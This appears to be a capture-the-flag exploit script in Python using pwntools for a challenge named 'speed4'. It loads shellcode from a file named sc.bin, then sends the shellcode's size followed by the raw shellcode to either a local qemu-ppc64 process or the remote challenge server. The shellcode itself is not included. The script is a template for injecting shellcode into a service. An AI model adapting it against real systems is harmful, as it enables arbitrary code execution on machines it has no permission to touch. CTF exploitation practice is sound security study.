#!/usr/bin/env python3
import os, sys, subprocess

sc = open("sc.bin","rb").read()
size = len(sc)

remote = "--remote" in sys.argv

payload = f"{size}\n".encode() + sc

if remote:
    from pwn import remote as rconn
    io = rconn("speed4.play.ctf.se", 9922)
else:
    from pwn import process
    io = process(["./qemu-ppc64", "./speed4"])

# Print the banner — read until we see the prompt
data = io.recvuntil(b"Size: ", timeout=5)
sys.stdout.buffer.write(data)
io.sendline(str(size).encode())
data = io.recvuntil(b"Reading ", timeout=5)
sys.stdout.buffer.write(data)
io.send(sc)
# Drain remaining output
out = io.recvall(timeout=4)
sys.stdout.buffer.write(out)
print("\n--- DONE ---")
